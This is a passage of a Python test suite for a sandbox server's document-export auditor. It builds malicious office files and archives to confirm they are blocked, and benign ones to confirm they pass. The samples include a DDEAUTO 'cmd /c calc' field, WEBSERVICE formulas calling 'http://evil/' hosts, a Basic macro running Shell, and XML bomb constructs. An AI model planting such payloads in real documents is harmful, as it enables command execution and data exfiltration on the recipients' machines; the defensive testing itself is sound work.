            '<w:hdr xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
            '<w:p><w:fldSimple w:instr="DDEAUTO cmd /c calc"/></w:p></w:hdr>',
        )
    assert srv_mod._audit_exported_archive(docx_hdr_svg.getvalue(), True) is not None

    # L-3: 5,000-digit PAX length/size returns clean refusal (no uncaught ValueError), and `encoding="idna"`/`"undefined"` doesn't crash!
    bad_pax_len_err, _ = srv_mod._parse_pax_records(b"9" * 5000 + b" x=1\n", is_global=False, max_entry_bytes=10_000_000)
    assert bad_pax_len_err is not None
    bad_pax_sz_err, _ = srv_mod._parse_pax_records(b"5009 size=" + b"9" * 5000 + b"\n", is_global=False, max_entry_bytes=10_000_000)
    assert bad_pax_sz_err is not None
    assert srv_mod._scan_payload(b'<?xml version="1.0" encoding="undefined"?><a/>') is None
    assert srv_mod._scan_payload(b'<?xml version="1.0" encoding="idna"?><a/>') is None
    assert srv_mod._scan_payload(gzip.compress(b'<?xml version="1.0" encoding="idna"?><a/>')) is None

    # L-5: `AKIAIOSF<b title="<a">ODNN7EXAMPLE" >` MUST be blocked as credential!
    assert "credential" in (srv_mod._scan_payload(b'AKIAIOSF<b title="<a">ODNN7EXAMPLE" >') or "")


def test_v10_audit_utf16_zip64_charrefs_odf_and_attr_formulas(tmp_path: Path) -> None:
    """Opus 5.6 v10 regressions (H-1, M-1..M-6, L-1..L-6):
    - H-1: 4-byte XML Appendix F UTF-16 detection catches `<?a \\u0100*60?>` tag bombs & DOCTYPE in O(1) RAM
    - M-1: Valid ZIP64 archives without 0xFFFF sentinels (`zip -` / `bsdtar --options zip:zip64`) pass when fields agree
    - M-2: Zero-padded hex/dec charrefs (`&#x0000000041;`, `&#000000065;`) decode & catch credentials
    - M-3: ODF `<table:named-range>` enforces `_MAX_DEFINED_NAMES` cap in O(1) RAM
    - M-4: Flat ODF (`.fods`/`.fodt`/`.fodp`) audited inside `.zip`, `.gz`, `.xml`, and direct export
    - M-5: Ordinary Writer (`ooow:Figure+1`, `ooow:<A1>+<B1>`) and Impress (`anim:formula`, `next-page`) pass
    - M-6: Attribute-held formulas (`calcext:color-scale-entry`, `<cfvo type="formula">`, pivot `cacheField`/`calculatedItem`) blocked
    - L-1..L-6: newline `<a` bypass, snapshot tar-header budget & nested compressible CSV, ODF SVG, safe functions, `[a"b.A1]`."""
    import gzip
    import io
    import struct
    import tarfile
    import zipfile

    from sandbox_mcp import office
    from sandbox_mcp import server as srv_mod

    # H-1: BOM-less UTF-16LE starting with `<?a \u0100*60?>` MUST trip BOTH tag-size guard & DOCTYPE check!
    u16_doctype = ('<?a ' + '\u0100' * 60 + '?><!DOCTYPE x><worksheet/>').encode("utf-16-le")
    with pytest.raises(ValueError, match="DOCTYPE"):
        g = office._SafeXmlGuardStream(io.BytesIO(u16_doctype))
        while g.read(65_536):
            pass
    u16_bomb = (
        '<?a ' + '\u0100' * 60 + '?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><c '
        + " ".join(f'a{i}=""' for i in range(40_000))
        + "/></worksheet>"
    ).encode("utf-16-le")
    with pytest.raises(ValueError, match="oversized XML tag"):
        g = office._SafeXmlGuardStream(io.BytesIO(u16_bomb))
        while g.read(65_536):
            pass

    # M-1: Valid ZIP64 with matching non-sentinel EOCD fields MUST pass; mismatched ZIP64 EOCD MUST fail!
    base_z = io.BytesIO()
    with zipfile.ZipFile(base_z, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("a.csv", "k,v\n1,2\n")
    raw_z = base_z.getvalue()
    eocd_pos = raw_z.rfind(b"PK\x05\x06")
    _disk, _cd_disk, ed, et, cd_sz, cd_off, _clen = struct.unpack_from("<HHHHIIH", raw_z, eocd_pos + 4)
    z64_off = cd_off + cd_sz
    z64_eocd = struct.pack("<IQHHIIQQQQ", 0x06064B50, 44, 45, 45, 0, 0, ed, et, cd_sz, cd_off)
    z64_loc = struct.pack("<IIQI", 0x07064B50, 0, z64_off, 1)
    valid_z64 = raw_z[:eocd_pos] + z64_eocd + z64_loc + raw_z[eocd_pos:]
    assert office.find_zip_eocd(valid_z64) is not None
    office.validate_office_input_bounds(valid_z64)
    assert srv_mod._scan_payload(valid_z64) is None
    assert srv_mod._audit_exported_archive(valid_z64, False) is None
    # Mismatched ZIP64 (claiming 0 entries while EOCD claims 1) MUST still fail!
    bad_z64_eocd = struct.pack("<IQHHIIQQQQ", 0x06064B50, 44, 45, 45, 0, 0, 0, 0, cd_sz, cd_off)
    bad_z64 = raw_z[:eocd_pos] + bad_z64_eocd + z64_loc + raw_z[eocd_pos:]
    assert office.find_zip_eocd(bad_z64) is None

    # M-2 & L-1: Zero-padded charrefs & newline `<a` bypass MUST catch credentials!
    for secret_payload in (
        b"&#x0000000041;KIAIOSFODNN7EXAMPLE",
        b"&#000000065;KIAIOSFODNN7EXAMPLE",
        b"&#" + b"0" * 100 + b"65;KIAIOSFODNN7EXAMPLE",
        b'AKIAIOSF<b title="\n<a">ODNN7EXAMPLE" >',
    ):
        assert "credential" in (srv_mod._scan_payload(secret_payload) or ""), f"missed: {secret_payload!r}"

    # M-3: ODF >5,000 `<table:named-range>` entries MUST abort immediately!
    many_nr = (
        '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
        'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0">'
        "<office:body><office:spreadsheet><table:named-expressions>"
        + "".join(f'<table:named-range table:name="N{i}" table:cell-range-address="$S.$A$1"/>' for i in range(5_100))
        + "</table:named-expressions></office:spreadsheet></office:body></office:document-content>"
    )
    nr_buf = io.BytesIO()
    with zipfile.ZipFile(nr_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
        zf.writestr("META-INF/manifest.xml", '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>')
        zf.writestr("content.xml", many_nr)
    assert srv_mod._audit_exported_archive(nr_buf.getvalue(), True) is not None

    # M-4: Flat ODF `.fods` with WEBSERVICE blocked inside `.zip`, `.fods.gz`, and renamed `.xml`; `.fodt`/`.fodp` macro blocked!
    evil_fods = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<office:document xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
        b'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" '
        b'office:mimetype="application/vnd.oasis.opendocument.spreadsheet">'
        b'<office:body><office:spreadsheet><table:table table:name="S"><table:table-row>'
        b'<table:table-cell table:formula="of:=WEBSERVICE(&quot;http://evil/&quot;)"/>'
        b"</table:table-row></table:table></office:spreadsheet></office:body></office:document>"
    )
    assert office.looks_like_flat_odf_bytes(evil_fods)
    assert srv_mod._audit_exported_archive(evil_fods, False) is not None
    assert srv_mod._audit_exported_archive(gzip.compress(evil_fods), False) is not None
    z_fods = io.BytesIO()
    with zipfile.ZipFile(z_fods, "w") as zf:
        zf.writestr("report.xml", evil_fods)
    assert srv_mod._audit_exported_archive(z_fods.getvalue(), False) is not None
    evil_fodt = (
        b'<office:document xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
        b'xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0" '
        b'xmlns:ooo="http://openoffice.org/2004/office" '
        b'office:mimetype="application/vnd.oasis.opendocument.text">'
        b'<office:scripts><office:script script:language="ooo:Basic">'
        b'<ooo:libraries><ooo:library-embedded ooo:name="Standard">'
        b'<ooo:module ooo:name="M1"><ooo:source-code>Shell("id")</ooo:source-code></ooo:module>'
        b"</ooo:library-embedded></ooo:libraries></office:script></office:scripts>"
        b"<office:body><office:text/></office:body></office:document>"
    )
    assert srv_mod._audit_exported_archive(evil_fodt, True) is not None

    # M-5 & L-4: Ordinary Writer `.odt` (captions, `ooow:` table formulas, matplotlib SVG with DOCTYPE) and
    # Impress `.odp` (`anim:formula`, `next-page` click action) MUST pass!
    odt_buf = io.BytesIO()
    with zipfile.ZipFile(odt_buf, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.text")
        zf.writestr("META-INF/manifest.xml", '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>')
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0" '
            'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0">'
            "<office:body><office:text>"
            '<text:p>Figure <text:sequence text:name="Figure" text:formula="ooow:Figure+1">1</text:sequence></text:p>'
            '<table:table table:name="T1"><table:table-row>'
            '<table:table-cell table:formula="ooow:&lt;A1&gt;+&lt;B1&gt;"/>'
            "</table:table-row></table:table>"
            "</office:text></office:body></office:document-content>",
        )
        zf.writestr("Pictures/chart.svg", '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"><svg/>')
    assert srv_mod._audit_exported_archive(odt_buf.getvalue(), True) is None

    odp_buf = io.BytesIO()
    with zipfile.ZipFile(odp_buf, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.presentation")
        zf.writestr("META-INF/manifest.xml", '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>')
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:anim="urn:oasis:names:tc:opendocument:xmlns:animation:1.0" '
            'xmlns:presentation="urn:oasis:names:tc:opendocument:xmlns:presentation:1.0" '
            'xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0">'
            "<office:body><office:presentation>"
            '<anim:animate anim:formula="width*sin(2.5*pi*$)"/>'
            '<presentation:event-listener script:event-name="dom:click" presentation:action="next-page"/>'
            "</office:presentation></office:body></office:document-content>",
        )
    assert srv_mod._audit_exported_archive(odp_buf.getvalue(), True) is None

    # M-6 & L-6: Attribute-held formulas (`calcext:color-scale-entry`, `<cfvo type="formula">`, pivot `cacheField` &
    # `calculatedItem`) AND unquoted `[a"b.A1]&WEBSERVICE(...)` MUST ALL be blocked!
    for bad_odf_frag in (
        '<calcext:color-scale-entry calcext:type="formula" calcext:value="of:=WEBSERVICE(&quot;http://evil/&quot;)"/>',
        '<calcext:formatting-entry calcext:type="formula" calcext:value="WEBSERVICE(&quot;http://evil/&quot;)"/>',
        '<calcext:condition calcext:value="cell-content()=[a&quot;b.A1]&amp;WEBSERVICE([.B1]&amp;&quot;&quot;)"/>',
    ):
        ob = io.BytesIO()
        with zipfile.ZipFile(ob, "w") as zf:
            zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
            zf.writestr("META-INF/manifest.xml", '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>')
            zf.writestr(
                "content.xml",
                '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
                'xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0">'
                f"<office:body><office:spreadsheet>{bad_odf_frag}</office:spreadsheet></office:body></office:document-content>",
            )
        assert srv_mod._audit_exported_archive(ob.getvalue(), True) is not None, f"missed ODF attr formula: {bad_odf_frag}"

    ss_ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    for part_name, body_xml in (
        ("xl/worksheets/sheet1.xml", f'<worksheet xmlns="{ss_ns}"><conditionalFormatting sqref="A1"><cfRule type="colorScale"><colorScale><cfvo type="formula" val="WEBSERVICE(&quot;http://evil/&quot;)"/></colorScale></cfRule></conditionalFormatting></worksheet>'),
        ("xl/pivotCache/pivotCacheDefinition1.xml", f'<pivotCacheDefinition xmlns="{ss_ns}"><cacheFields><cacheField name="Evil" formula="WEBSERVICE(&quot;http://evil/&quot;)"/></cacheFields></pivotCacheDefinition>'),
        ("xl/pivotTables/pivotTable1.xml", f'<pivotTableDefinition xmlns="{ss_ns}"><calculatedItems><calculatedItem formula="WEBSERVICE(&quot;http://evil/&quot;)"/></calculatedItems></pivotTableDefinition>'),
    ):
        xb = io.BytesIO()
        with zipfile.ZipFile(xb, "w") as zf:
            zf.writestr("[Content_Types].xml", '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
            zf.writestr(part_name, body_xml)
        assert srv_mod._audit_exported_archive(xb.getvalue(), True) is not None, f"missed XLSX attr formula: {part_name}"

    # L-5: Safe Excel & LibreOffice functions MUST pass!
    for safe_fn in (
        "=SINH(1)", "=TANH(1)", "=HEX2DEC(\"FF\")", "=GAMMALN(5)", "=TTEST(A1:A5,B1:B5,2,1)",
        "=_xlfn.T.TEST(A1:A5,B1:B5,2,1)", "=_xlfn.BETA.DIST(0.5,2,3,TRUE)", "=_xlfn.BITAND(5,3)",
        "=RAWSUBTRACT(1,0.9)", "=WEEKNUM_OOO(A1,2)",
    ):
        assert office.is_safe_excel_formula(safe_fn), f"safe function blocked: {safe_fn}"

    # L-2 & L-3: Snapshot with nested compressible `.csv.gz` (>100:1) MUST pass!
    comp_csv = gzip.compress(("a,b,c\n" + "1,2,3\n" * 200_000).encode())
    snap_buf = io.BytesIO()
    with tarfile.open(fileobj=snap_buf, mode="w:gz") as tf:
        ti = tarfile.TarInfo("data.csv.gz")
        ti.size = len(comp_csv)
        tf.addfile(ti, io.BytesIO(comp_csv))
    blk_s, _, _ = srv_mod._inspect_tar_gz(snap_buf.getvalue())
    assert blk_s is None, f"compressible nested .csv.gz blocked in snapshot: {blk_s}"


def test_v11_audit_xmlns_odf_decoy_cfvo_pivot_quadratic_and_lows(tmp_path: Path) -> None:
    """Opus 5.6 v11 regressions (H-1, M-1..M-4, L-1..L-5):
    - H-1: Excessive `xmlns:*` declarations abort immediately via `start-ns` + `_SafeXmlGuardStream` across
      sheets, `[Content_Types].xml`, and `.rels` so libxml2's per-thread `xmlDict` never leaks across exports
    - M-1: ODF `calcext:color-scale-entry` / `formatting-entry` decoy attrs (`x:type="number"`, `x:value="1"`) blocked
    - M-2: XLSX `<cfvo type="num"|"percent"|"percentile" val="WEBSERVICE(...)"/>` blocked while numeric `<cfvo>` passes
    - M-3: Ordinary PivotTable `<cacheField formula="'Unit Price'*Qty"/>` and `<calculatedItem formula="North+South"/>`
      pass while disallowed pivot functions still fail
    - M-4: Strictly O(N) comment/PI stripping in `server.py` & `office.py` handles 4 MB `<!---->` & 9 MB `<?a?>` in <2s
    - L-1..L-5: `x>y<a` quoted tag bypass, 450-digit charrefs straddling 256 KB boundary, flat ODF `.xml` with >512B
      comment inside OOXML, Impress `#Slide 3` / `last-visited-page` & Writer `ooow:price*qty` / `ooow:"Acme"`,
      and NUL-padded `bsdtar --format zip -cf -` archives."""
    import asyncio
    import io
    import shutil
    import subprocess
    import time
    import zipfile

    from sandbox_mcp import office
    from sandbox_mcp import server as srv_mod

    ss_ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"

    # H-1: Many distinct `xmlns:*` declarations across elements OR on a single element MUST abort immediately,
    # including across sequential exports on a single asyncio event loop!
    def _make_xmlns_xlsx(prefix: str, count_el: int = 30, per_el: int = 20) -> bytes:
        rows = "".join(
            "<a " + " ".join(f'xmlns:{prefix}{i}_{j}="u"' for j in range(per_el)) + "/>"
            for i in range(count_el)
        )
        xb = io.BytesIO()
        with zipfile.ZipFile(xb, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("[Content_Types].xml", '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
            zf.writestr("xl/worksheets/sheet1.xml", f'<worksheet xmlns="{ss_ns}">{rows}</worksheet>')
        return xb.getvalue()

    async def _run_seq_xmlns() -> list[str | None]:
        res = []
        for pfx in ("a", "b", "c"):
            raw_x = _make_xmlns_xlsx(pfx)
            res.append(await asyncio.to_thread(srv_mod._audit_exported_archive, raw_x, True))
        return res

    seq_res = asyncio.run(_run_seq_xmlns())
    assert all(r is not None and "namespace" in r.lower() for r in seq_res), f"xmlns bomb not blocked: {seq_res}"

    # Single-tag xmlns flood (300 xmlns on one tag) blocked BEFORE libxml2 even sees it
    single_tag_ns = _make_xmlns_xlsx("s", count_el=1, per_el=300)
    err_single = srv_mod._audit_exported_archive(single_tag_ns, True)
    assert err_single is not None and "namespace" in err_single.lower()

    # `[Content_Types].xml` and `.rels` xmlns flood also blocked
    ct_ns_buf = io.BytesIO()
    with zipfile.ZipFile(ct_ns_buf, "w") as zf:
        ct_rows = "".join(f'<x xmlns:p{i}="u"/>' for i in range(300))
        zf.writestr("[Content_Types].xml", f'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">{ct_rows}</Types>')
        zf.writestr("xl/workbook.xml", f'<workbook xmlns="{ss_ns}"/>')
    assert srv_mod._audit_exported_archive(ct_ns_buf.getvalue(), True) is not None

    # M-1: ODF decoy attribute (`x:type="number"` or `x:value="1"`) MUST NOT bypass `calcext` formula audit!
    for decoy_frag in (
        '<calcext:color-scale-entry calcext:type="formula" calcext:value="WEBSERVICE(&quot;http://x.y/&quot;&amp;[.A1])" x:type="number"/>',
        '<calcext:color-scale-entry calcext:type="formula" calcext:value="WEBSERVICE(&quot;http://x.y/&quot;&amp;[.A1])" x:value="1"/>',
        '<calcext:formatting-entry calcext:type="number" calcext:value="WEBSERVICE(&quot;http://x.y/&quot;&amp;[.A1])"/>',
    ):
        ob = io.BytesIO()
        with zipfile.ZipFile(ob, "w") as zf:
            zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
            zf.writestr("META-INF/manifest.xml", '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>')
            zf.writestr(
                "content.xml",
                '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
                'xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0" '
                'xmlns:x="urn:decoy:1.0">'
                f"<office:body><office:spreadsheet>{decoy_frag}</office:spreadsheet></office:body></office:document-content>",
            )
        assert srv_mod._audit_exported_archive(ob.getvalue(), True) is not None, f"ODF decoy bypassed: {decoy_frag}"

    # M-2: XLSX `<cfvo>` with ANY type (`num`, `percent`, `percentile`) and formula `val` MUST be blocked; numeric passes!
    for bad_cfvo in (
        '<cfvo type="num" val="WEBSERVICE(&quot;http://x/&quot;&amp;A1)"/>',
        '<cfvo type="percent" val="WEBSERVICE(&quot;http://x/&quot;&amp;A1)"/>',
        '<cfvo type="percentile" val="=WEBSERVICE(&quot;http://x/&quot;&amp;A1)"/>',
    ):
        xb = io.BytesIO()
        with zipfile.ZipFile(xb, "w") as zf:
            zf.writestr("[Content_Types].xml", '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
            zf.writestr("xl/worksheets/sheet1.xml", f'<worksheet xmlns="{ss_ns}"><conditionalFormatting sqref="A1"><cfRule type="colorScale"><colorScale>{bad_cfvo}</colorScale></cfRule></conditionalFormatting></worksheet>')
        assert srv_mod._audit_exported_archive(xb.getvalue(), True) is not None, f"cfvo bypassed: {bad_cfvo}"

    good_cfvo_buf = io.BytesIO()
    with zipfile.ZipFile(good_cfvo_buf, "w") as zf:
        zf.writestr("[Content_Types].xml", '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        zf.writestr(
            "xl/worksheets/sheet1.xml",
            f'<worksheet xmlns="{ss_ns}"><conditionalFormatting sqref="A1:A10"><cfRule type="colorScale"><colorScale>'
            '<cfvo type="min"/><cfvo type="percentile" val="50"/><cfvo type="num" val="-12.5"/><cfvo type="max"/>'
            "</colorScale></cfRule></conditionalFormatting></worksheet>",
        )
    assert srv_mod._audit_exported_archive(good_cfvo_buf.getvalue(), True) is None

    # M-3: Ordinary PivotTables (`'Unit Price'*Qty`, `North+South`) MUST pass; unsafe pivot functions MUST still fail!
    good_piv = io.BytesIO()
    with zipfile.ZipFile(good_piv, "w") as zf:
        zf.writestr("[Content_Types].xml", '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        # Put pivotTable BEFORE pivotCache alphabetically to test deferred resolution too!
        zf.writestr(
            "xl/a_pivotTable1.xml",
            f'<pivotTableDefinition xmlns="{ss_ns}"><calculatedItems><calculatedItem formula="North+South"/></calculatedItems></pivotTableDefinition>',
        )
        zf.writestr(
            "xl/z_pivotCacheDefinition1.xml",
            f'<pivotCacheDefinition xmlns="{ss_ns}"><cacheFields>'
            '<cacheField name="Region"><sharedItems><s v="North"/><s v="South"/></sharedItems></cacheField>'
            '<cacheField name="Unit Price"/><cacheField name="Qty"/>'
            '<cacheField name="M" formula="\'Unit Price\'*Qty"/>'
            "</cacheFields></pivotCacheDefinition>",
        )
    assert srv_mod._audit_exported_archive(good_piv.getvalue(), True) is None

    bad_piv = io.BytesIO()
    with zipfile.ZipFile(bad_piv, "w") as zf:
        zf.writestr("[Content_Types].xml", '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        zf.writestr(
            "xl/pivotCache/pivotCacheDefinition1.xml",
            f'<pivotCacheDefinition xmlns="{ss_ns}"><cacheFields>'
            '<cacheField name="WEBSERVICE"/><cacheField name="Bad" formula="\'WEBSERVICE\'(&quot;http://x/&quot;)"/>'
            "</cacheFields></pivotCacheDefinition>",
        )
    assert srv_mod._audit_exported_archive(bad_piv.getvalue(), True) is not None

    # M-4: Strictly O(N) comment/PI stripping: 4 MB `<!---->` and 4 MB `<?a?>` finish in <2s (was 29.9s timeout!).
    for blob in (b"<!---->" * 570_000, b"<?a?>" * 800_000):
        t0 = time.monotonic()
        assert srv_mod._scan_payload(blob) is None
        assert (time.monotonic() - t0) < 2.5, f"quadratic slowdown on {blob[:10]!r}"
    # Also verify `_SafeXmlGuardStream._scan_states` is O(N) on 2 MB of `<!---->`
    t0 = time.monotonic()
    gs = office._SafeXmlGuardStream(io.BytesIO(b"<root>" + b"<!---->" * 250_000 + b"</root>"))
    while gs.read(65_536):
        pass
    assert (time.monotonic() - t0) < 2.0

    # L-1: `AKIAIOSF<b title="x>y<a">ODNN7EXAMPLE" >` MUST be blocked as credential!
    assert "credential" in (srv_mod._scan_payload(b'AKIAIOSF<b title="x>y<a">ODNN7EXAMPLE" >') or "")
    assert "credential" in (srv_mod._scan_payload(b"AKIAIOSF<b title='x>y<a'>ODNN7EXAMPLE' >") or "")

    # L-2: Key written as 450-digit zero-padded charrefs straddling the 256 KB boundary MUST be blocked!
    key = "AKIAIOSFODNN7EXAMPLE"
    encoded_key = "".join(f"&#{'0' * 450}{ord(c)};" for c in key).encode("ascii")
    padded_secret = (b"x" * (262_144 - len(encoded_key) // 2)) + encoded_key + (b"y" * 1024)
    assert "credential" in (srv_mod._scan_payload(padded_secret) or "")

    # L-3: Flat ODF `.xml` inside OOXML with a 2 KB leading comment before `<office:document>` MUST be blocked!
    fods_long_comment = (
        b"<?xml version='1.0' encoding='UTF-8'?>"
        + b"<!--" + (b"x" * 2_000) + b"-->"
        + b'<office:document xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
        b'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0">'
        b'<office:body><office:spreadsheet><table:table table:name="S"><table:table-row>'
        b'<table:table-cell table:formula="of:=WEBSERVICE(&quot;http://evil/&quot;)"/>'
        b"</table:table-row></table:table></office:spreadsheet></office:body></office:document>"
    )
    oo_with_fods = io.BytesIO()
    with zipfile.ZipFile(oo_with_fods, "w") as zf:
        zf.writestr("[Content_Types].xml", '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        zf.writestr("xl/workbook.xml", f'<workbook xmlns="{ss_ns}"/>')
        zf.writestr("xl/customXml/item1.xml", fods_long_comment)
    assert srv_mod._audit_exported_archive(oo_with_fods.getvalue(), True) is not None

    # L-4: Impress `#Slide 3` & `last-visited-page` + Writer `ooow:price*qty` & `ooow:"Acme"` MUST pass!
    odp_nav = io.BytesIO()
    with zipfile.ZipFile(odp_nav, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.presentation")
        zf.writestr("META-INF/manifest.xml", '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>')
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:presentation="urn:oasis:names:tc:opendocument:xmlns:presentation:1.0" '
            'xmlns:xlink="http://www.w3.org/1999/xlink" '
            'xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0">'
            "<office:body><office:presentation>"
            '<presentation:event-listener script:event-name="dom:click" presentation:action="show" xlink:href="#Slide 3"/>'
            '<presentation:event-listener script:event-name="dom:click" presentation:action="last-visited-page"/>'
            "</office:presentation></office:body></office:document-content>",
        )
    assert srv_mod._audit_exported_archive(odp_nav.getvalue(), True) is None
    # External href on presentation:event-listener MUST still be blocked!
    odp_evil = io.BytesIO()
    with zipfile.ZipFile(odp_evil, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.presentation")
        zf.writestr("META-INF/manifest.xml", '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>')
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:presentation="urn:oasis:names:tc:opendocument:xmlns:presentation:1.0" '
            'xmlns:xlink="http://www.w3.org/1999/xlink">'
            '<office:body><office:presentation>'
            '<presentation:event-listener presentation:action="show" xlink:href="http://evil/x"/>'
            "</office:presentation></office:body></office:document-content>",
        )
    assert srv_mod._audit_exported_archive(odp_evil.getvalue(), True) is not None

    odt_vars = io.BytesIO()
    with zipfile.ZipFile(odt_vars, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.text")
        zf.writestr("META-INF/manifest.xml", '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>')
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0">'
            "<office:body><office:text>"
            '<text:p><text:expression text:formula="ooow:price*qty">100</text:expression>'
            '<text:variable-set text:name="Co" text:formula="ooow:&quot;Acme&quot;">Acme</text:variable-set></text:p>'
            "</office:text></office:body></office:document-content>",
        )
    assert srv_mod._audit_exported_archive(odt_vars.getvalue(), True) is None

    # L-5: `bsdtar --format zip -cf -` (NUL-padded <= 10,240 bytes after EOCD) MUST pass; non-NUL trailing MUST fail!
    csv_f = tmp_path / "a.csv"
    csv_f.write_text("k,v\n1,2\n")
    if shutil.which("bsdtar"):
        bsdtar_zip = subprocess.check_output(
            ["bsdtar", "--format", "zip", "-cf", "-", "-C", str(tmp_path), "a.csv"]
        )
        assert office.find_zip_eocd(bsdtar_zip) is not None
        assert srv_mod._scan_payload(bsdtar_zip) is None
        assert srv_mod._audit_exported_archive(bsdtar_zip, False) is None
    # Non-NUL byte after EOCD MUST STILL be rejected!
    plain_z = io.BytesIO()
    with zipfile.ZipFile(plain_z, "w") as zf:
        zf.writestr("a.csv", "k,v\n1,2\n")
    assert office.find_zip_eocd(plain_z.getvalue() + b"\x00" * 100) is not None
    assert office.find_zip_eocd(plain_z.getvalue() + b"\x00" * 100 + b"X") is None


async def test_v12_audit_fresh_thread_redos_pivot_tags_manifest_and_flat_odf(monkeypatch: pytest.MonkeyPatch) -> None:
    """Opus 5.6 v12 regressions (attack repros AND benign counterparts) through real `server.create()` tools:
    - H-1: audits run in short-lived threads (libxml2 frees its per-thread `xmlDict`); PI and name-length caps
    - H-2: O(N) ODF condition auditing (`a-a-...`, unclosed/nested `is-true-formula(`, unclosed `[`)
    - M-1: PivotTable captions with 5,000+ items, trailing spaces, numeric items, and `[`/`]`/`|`
    - L-1: credentials split by markup that XML and HTML5 parsers tokenize differently
    - L-2: the standard OASIS manifest DOCTYPE (macOS `textutil`), and nothing else
    - L-3: prefixed ZIP with a 62 KB comment + 10 KB of NUL padding
    - L-4: Writer string literals holding URLs/pipes and Impress `#Q1..Q2` slide links
    - L-5: flat ODF behind a prolog of any length, in every container"""
    import asyncio
    import contextlib
    import contextvars
    import gzip
    import io
    import tarfile
    import threading
    import time
    import zipfile
    from types import SimpleNamespace
    from xml.sax.saxutils import quoteattr

    from sandbox_mcp import office
    from sandbox_mcp import server as srv_mod

    files: dict[str, bytes] = {}

    class _Core:
        async def runtime_config(self, **_kw):
            return {}

        async def create_artifact(self, **_kw):
            return "art_1"

        async def record_reads(self, *_a, **_kw):
            return None

        async def check_tool_approval(self, *_a, **_kw):
            return {"status": "ok"}

    class _Backend:
        async def get_file(self, _handle, path, **_kw):
            return files[path]

        async def run(self, *_a, **_kw):
            return SimpleNamespace(exit_code=0, stdout="", stderr="")

    class _Store:
        url = "postgresql://unused"

        async def event(self, *_a, **_kw):
            return None

    class _Artifacts:
        async def put(self, _space, _epoch, name, _data):
            return f"mem://{name}"

    mcp_server = srv_mod.create(
        core=_Core(),  # type: ignore[arg-type]
        backend=_Backend(),  # type: ignore[arg-type]
        store=_Store(),  # type: ignore[arg-type]
        artifacts=_Artifacts(),  # type: ignore[arg-type]
        snapshots=object(),  # type: ignore[arg-type]
    )
    claims = SimpleNamespace(space="spc_1", epoch=1, task_id="tsk_1", root_task="tsk_1", sub="u1")
    fake_held = SimpleNamespace(
        session_id="ses_1",
        sandbox_id="sbx_1",
        handle="h_1",
        notice=None,
